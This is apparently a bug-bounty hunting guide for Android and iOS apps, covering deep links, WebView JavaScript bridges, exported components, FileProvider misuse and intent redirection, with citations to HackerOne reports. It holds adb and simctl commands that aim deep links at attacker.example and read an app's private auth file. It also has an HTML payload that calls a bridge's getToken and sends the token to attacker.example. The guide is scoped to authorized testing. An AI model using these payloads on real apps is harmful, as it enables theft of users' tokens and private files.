---
name: hunt-mobile-webview-deeplink
description: Hunting skill for Android and iOS app trust boundaries — deep links, app links and universal links that load attacker URLs into authenticated WebViews or HTTP clients (bearer token theft), JavaScript bridges (addJavascriptInterface, WKScriptMessageHandler) reachable from web content, WebView file access settings, exported activities/services/receivers/providers and FileProvider roots that hand out private files, intent redirection and PendingIntent misuse, unprotected broadcasts, biometric gates not bound to crypto, and app-specific auth endpoints. Includes static triage of the manifest and decompiled code plus adb/Frida dynamic checks. Built from 26 cited HackerOne reports out of 218 in the class.
sources: hackerone_public, kb_corpus, owasp_mastg
report_count: 26
---

## Crown Jewel Targets

- **Deep link handlers** that take a URL — token theft through a single tap ($6,337 in
  disclosed data).
- **WebViews with bridges** — a bridge method returning a token or performing an action
  equals account takeover from any web page the WebView can be steered to.
- **Exported components** that read, copy, upload or display files by path or URI.
- **Mobile-only API endpoints** (login by phone, account linking) with weaker checks than
  the web.

## Attack Surface Signals

Static (decompile with `jadx`/`apktool`; for iOS, `class-dump` and the `Info.plist`):
- `AndroidManifest.xml`: `android:exported="true"`, `<intent-filter>` with
  `<data android:scheme=…>`, `android:autoVerify`, `<provider … android:grantUriPermissions>`,
  `FileProvider` paths with `<root-path>` or broad `<external-path>`.
- Code: `loadUrl(`, `evaluateJavascript(`, `addJavascriptInterface(`,
  `@JavascriptInterface`, `setAllowFileAccess(true)`,
  `setAllowUniversalAccessFromFileURLs(true)`, `getIntent().getData()`,
  `getParcelableExtra("android.intent.extra.INTENT")`, `startActivity(intent)` on received
  intents, `PendingIntent.getActivity(… FLAG_MUTABLE …)`.
- iOS: `CFBundleURLTypes`, associated domains, `WKScriptMessageHandler`,
  `application(_:open:options:)`, `WKWebView` `loadFileURL`.

## Step-by-Step Hunting Methodology

1. **Map entry points.** List every exported component and every URL scheme/host/path the
   app handles; for each, find the handler code and what it does with parameters.
2. **Deep link → URL.** For handlers that take a URL or path, pass your own HTTPS origin.
   Watch your server: does the request carry `Authorization`, cookies, or a token in the
   query? Is the page opened in an in-app WebView with the session?
3. **Origin checks.** If a host allowlist exists, try
   `https://allowed.example.attacker.example`, `https://attacker.example\@allowed.example`,
   `https://allowed.example.evil`, `javascript:`, `intent:`, `file:`, open redirects on the
   allowed host (`hunt-open-redirect`).
4. **Bridges.** Once your page loads in the WebView, enumerate exposed objects
   (`Object.keys(window)`, known interface names from the code) and call each method.
5. **File theft.** Send intents to exported components with `file:///data/data/<pkg>/…`
   and `content://` URIs; check FileProvider roots; test upload/share flows that read
   caller-supplied paths.
6. **Intent redirection.** Components that forward received intents (`extra.INTENT`)
   let you reach non-exported components.
7. **Local storage.** `run-as` on debuggable builds or a rooted test device: shared prefs,
   databases, logs and backups for tokens.
8. **Local auth.** Start internal activities directly to skip biometric or PIN screens;
   check whether the biometric result is bound to a `CryptoObject`.
9. **Server side.** Proxy the app (`hunt-crypto-misuse` for pinning); mobile API endpoints
   go through the normal web skills.

## Payload & Detection Patterns

```bash
# Android: fire deep links and intents (test device or emulator)
adb shell am start -W -a android.intent.action.VIEW -d "app://open?url=https://attacker.example/x" com.target.app
adb shell am start -n com.target.app/.ExportedActivity --eu file "file:///data/data/com.target.app/shared_prefs/auth.xml"
adb shell content query --uri content://com.target.app.provider/
# iOS simulator
xcrun simctl openurl booted "app://open?url=https://attacker.example/x"
```

```html
<!-- attacker page loaded in the WebView -->
<script>
  for (const k of Object.keys(window)) if (/bridge|android|native|app/i.test(k)) console.log(k);
  try { fetch('https://attacker.example/t?d=' + encodeURIComponent(Android.getToken())) } catch (e) {}
</script>
```

Frida (test device): hook `WebView.loadUrl` and `addJavascriptInterface` to log what loads
and which objects are exposed.

## Common Root Causes

- URL parameters from deep links passed to `loadUrl` or an authenticated HTTP client
  without a strict allowlist.
- Global WebView settings (JavaScript, file access, bridges) applied to every page.
- Components exported by default (`intent-filter` without `android:exported="false"` on
  older targets).
- FileProvider configured with the root path.
- Authentication headers attached to every request instead of to the API host.

## Bypass Techniques

- Host allowlist by `contains`/`endsWith` → crafted hosts; userinfo `@` tricks.
- Scheme check missing → `javascript:` and `file:` URLs.
- Exported=false → intent redirection through an exported component.
- Fixed in Android → check iOS (and vice versa); check older app versions still accepted
  by the API.

## Gate 0 Validation

1. A PoC app or a link (one tap) on a test device, with your own account.
2. Captured token or file content on your server, or a bridge call performing an action.
3. App version and platform; the user interaction required.
4. No real users' data; tokens revoked after testing.

## Real Impact Examples

### Scenario A: bearer token from a deep link
A deep link opened a URL from its parameter in a component that attached the user's
bearer token to the request; a link to an attacker host captured the token
(<https://hackerone.com/reports/1372667>).

### Scenario B: WebView bridge takeover
A WebView accepted injected JavaScript and exposed a native bridge; calling it gave the
attacker the app's privileges (<https://hackerone.com/reports/1343300>).

## Related Skills & Chains

- `hunt-oauth` — mobile redirect URIs and custom schemes in OAuth flows.
- `hunt-open-redirect` — allowlist bypass via redirects on the trusted host.
- `hunt-crypto-misuse` — certificate validation and pinning.
- `hunt-info-disclosure` — keys and endpoints in the package.
- `hunt-electron-desktop` — the same bridge problem on desktop.
